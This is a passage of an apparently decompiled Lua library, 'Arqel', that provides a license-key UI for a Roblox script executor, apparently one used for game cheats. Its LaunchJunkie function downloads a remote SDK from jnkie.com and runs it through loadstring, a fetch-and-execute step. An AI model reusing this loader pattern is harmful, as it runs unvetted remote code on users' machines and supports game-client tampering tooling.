                        if not (v12.Options.KeylessUI ~= false) then
                            v343()
                            return 
                        end

                        v379()
                    until true

                    while not getgenv().SCRIPT_KEY do
                        task.wait(0.1)
                    end
                end)
                break
            end

            v12:Notify("Executed", "Script loaded successfully!", 2, "success")

            if v12.Callbacks.OnSuccess then
                v12.Callbacks.OnSuccess()
            end
        end
    until true
end

v12.LaunchJunkie = function(v521, v522)
    assert(v522 and v522.Service and v522.Identifier and v522.Provider, "Config required: Service, Identifier, Provider")
    v13.IsJunkieMode = true
    local v523 = getgenv().SCRIPT_KEY

    if not v523 or v523 == "" then
        getgenv().ArqelClosed = false
        v192(function()
            local v524, v525 = pcall(function()
                return loadstring(game:HttpGet("https://jnkie.com/sdk/library.lua"))()
            end)
            local v526 = false
            local v527 = false
            local v528 = false
            local v529 = false
            local v530
            local v531
            local v532
            local v533

            repeat
                if not v524 or not v525 then
                    v12:Notify("Error", "Failed to load Junkie SDK", 5, "error")
                else
                    v525.service = v522.Service
                    v525.identifier = v522.Identifier
                    v525.provider = v522.Provider
                    v13.Junkie = v525

                    if v12.Links.GetKey == "" then
                        pcall(function()
                            v12.Links.GetKey = v525.get_key_link()
                        end)
                    end

                    v13.ValidateFunction = function(v534)
                        return v525.check_key(v534)
                    end

                    if v12.Options.Keyless ~= v530 then
                        local v535 = v12.Options.Keyless

                        repeat
                            if v535 ~= true then
                                if v12.Storage.AutoLoad then
                                    v531 = v28()

                                    if not (not v531 or not (v531 ~= "")) then
                                        v12:Notify("Checking", "Validating saved key...", 2, "shield")
                                        task.wait(0.5)
                                        v532, v533 = pcall(function()
                                            return v525.check_key(v531)
                                        end)

                                        if not (not v532 or (not v533 or not v533.valid)) then
                                            getgenv().SCRIPT_KEY = v531
                                            v12:Notify("Welcome Back", "Key validated!", 2, "success")

                                            if not v12.Callbacks.OnSuccess then
                                                v526 = true
                                                break
                                            end

                                            v12.Callbacks.OnSuccess()
                                            v526 = true
                                            break
                                        end

                                        v32()
                                        v12:Notify("Expired", "Saved key is no longer valid", 3, "warning")
                                        task.wait(1)
                                    end
                                end

                                v415()
                                break
                            end

                            if not (v12.Options.KeylessUI ~= false) then
                                v343()
                                v526 = true
                                break
                            end

                            v379()
                        until true

                        if v526 then
                            break
                        end

                        while true do
                            v531 = getgenv().SCRIPT_KEY

                            if v531 then
                                break
                            end

                            v531 = task.wait
                            v531(0.1)
                        end
                    else
                        local v536, v537 = pcall(function()
                            return v525.check_key("KEYLESS")
                        end)

                        if not v536 or not v537 or not v537.valid then
                            v527 = true
                            break
                        end

                        if not (v12.Options.KeylessUI ~= false) then
                            v528 = true
                            break
                        end

                        v379()

                        while not getgenv().SCRIPT_KEY do
                            task.wait(0.1)
                        end
                    end
                end
            until true

            if v527 then
                if v12.Storage.AutoLoad then
                    v531 = v28()

                    if not (not v531 or not (v531 ~= "")) then
                        v12:Notify("Checking", "Validating saved key...", 2, "shield")
                        task.wait(0.5)
                        v532, v533 = pcall(function()
                            return v525.check_key(v531)
                        end)

                        if not (not v532 or (not v533 or not v533.valid)) then
                            getgenv().SCRIPT_KEY = v531
                            v12:Notify("Welcome Back", "Key validated!", 2, "success")

                            if v12.Callbacks.OnSuccess then
                                v529 = true
                            end
                        else
                            v32()
                            v12:Notify("Expired", "Saved key is no longer valid", 3, "warning")
                            task.wait(1)
                            v415()

                            while true do
                                v531 = getgenv().SCRIPT_KEY

                                if v531 then
                                    break
                                end

                                v531 = task.wait
                                v531(0.1)
                            end
                        end
                    else
                        v415()

                        while true do
                            v531 = getgenv().SCRIPT_KEY

                            if v531 then
                                break
                            end

                            v531 = task.wait
                            v531(0.1)
                        end
                    end
                else
                    v415()

                    while true do
                        v531 = getgenv().SCRIPT_KEY

                        if v531 then
                            break
                        end

                        v531 = task.wait
                        v531(0.1)
                    end
                end
            end

            if v528 then
                v343()
            end

            if v529 then
                v12.Callbacks.OnSuccess()
            end
        end)
    else
        v12:Notify("Executed", "Script loaded successfully!", 2, "success")

        if v12.Callbacks.OnSuccess then
            v12.Callbacks.OnSuccess()
        end
    end
end

v12.GetSavedKey = function()
    return v28()
end

v12.ClearSavedKey = function()
    return v32()
end

getgenv().Arqel = v12

return v12
